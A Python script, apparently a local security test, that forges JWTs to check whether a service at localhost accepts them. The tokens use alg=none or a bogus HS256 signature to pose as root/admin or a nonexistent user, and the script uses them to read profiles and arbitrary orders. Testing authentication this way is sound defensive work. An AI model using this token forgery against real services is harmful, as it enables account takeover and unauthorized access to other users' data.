import json, base64, urllib.request, urllib.error

BASE = "http://127.0.0.1:8899"

def b64u(d): return base64.urlsafe_b64encode(d).decode().rstrip("=")

def mk(header, payload):
    h = b64u(json.dumps(header, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."  # 空签名

def req(method, path, token=None, headers=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token: r.add_header("Authorization", "Bearer " + token)
    for k, v in (headers or {}).items(): r.add_header(k, v)
    try:
        with urllib.request.urlopen(r, timeout=5) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

print("=== 1) alg=none 伪造 root/admin ===")
t1 = mk({"alg":"none","typ":"JWT"}, {"sub":"root","role":"admin","tenant":"t0"})
print(req("GET","/api/user/profile",t1))

print("\n=== 2) HS256 + 错误签名(不认密钥)伪造 ===")
fake = mk({"alg":"HS256","typ":"JWT"}, {"sub":"root","role":"admin","tenant":"t0"})[:-1] + "AAAA"
print("token:", fake)
print(req("GET","/api/user/profile",fake))

print("\n=== 3) alg=none 伪造 sub 为不存在的幽灵用户 ===")
t3 = mk({"alg":"none"}, {"sub":"ghost","role":"admin","tenant":"t9"})
print(req("GET","/api/user/profile",t3))

print("\n=== 4) 伪造 root 令牌读任意订单 ===")
for i in (1,2,3):
    s,b = req("GET", f"/api/orders/{i}", t1)
    print(i, s, b.replace("\n","")[:220])

print("\n=== 5) 无 token 访问 profile 应 401 ===")
print(req("GET","/api/user/profile"))
